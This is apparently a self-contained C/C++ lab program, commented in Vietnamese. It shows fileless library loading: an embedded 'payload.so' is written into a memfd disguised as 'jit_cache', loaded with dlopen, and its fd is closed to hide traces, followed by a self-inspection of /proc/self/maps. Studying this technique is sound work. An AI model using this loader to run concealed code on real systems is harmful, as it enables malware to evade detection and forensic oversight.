#include <sys/syscall.h>
#include <sys/mman.h>
#include <dlfcn.h>
#include <unistd.h>
#include <stdio.h>
#include <string.h>

// Symbol được tạo ra bởi objcopy từ payload.so
// Tên symbol = tên file, dấu . và / được đổi thành _
extern "C" {
    extern const char _binary_payload_so_start[];
    extern const char _binary_payload_so_end[];
    extern const size_t _binary_payload_so_size;
}

int main() {
    printf("[*] Memfd Loader Started\n");

    // 1. Tính size payload
    size_t size = (size_t)(_binary_payload_so_end - _binary_payload_so_start);
    printf("[*] Payload size: %zu bytes\n", size);

    // 2. Tạo anonymous memory file
    int fd = (int)syscall(SYS_memfd_create, "jit_cache", MFD_CLOEXEC);
    if (fd < 0) {
        perror("[-] memfd_create failed");
        return 1;
    }
    printf("[*] Created anonymous fd: %d\n", fd);

    // 3. Ghi payload vào fd
    ssize_t written = write(fd, _binary_payload_so_start, size);
    if (written != (ssize_t)size) {
        perror("[-] write failed");
        return 1;
    }
    printf("[*] Wrote %zd bytes to memfd\n", written);

    // 4. Verify trong /proc/self/maps trước khi dlopen
    char path[64];
    snprintf(path, sizeof(path), "/proc/self/fd/%d", fd);
    printf("[*] Loading from: %s\n", path);

    // 5. dlopen từ /proc/self/fd/<n>
    void* handle = dlopen(path, RTLD_NOW);
    if (!handle) {
        fprintf(stderr, "[-] dlopen failed: %s\n", dlerror());
        close(fd);
        return 1;
    }
    printf("[+] Library loaded successfully!\n");

    // 6. Đóng fd — mapping vẫn tồn tại trong bộ nhớ
    //    nhưng tên /proc/self/fd/N biến mất
    close(fd);
    printf("[*] fd closed — no trace in /proc/self/fd/ anymore\n");

    // 7. Verify: đọc /proc/self/maps, tìm memfd entry
    printf("[*] Checking /proc/self/maps for anonymous mapping:\n");
    FILE* maps = fopen("/proc/self/maps", "r");
    char line[512];
    while (maps && fgets(line, sizeof(line), maps)) {
        if (strstr(line, "memfd") || strstr(line, "jit_cache")) {
            printf("    FOUND: %s", line);
        }
    }
    if (maps) fclose(maps);

    // Giữ process sống để bạn có thể inspect từ terminal khác
    printf("[*] Sleeping 60s — check /proc/%d/maps from another terminal\n",
           getpid());
    sleep(60);

    dlclose(handle);
    return 0;
}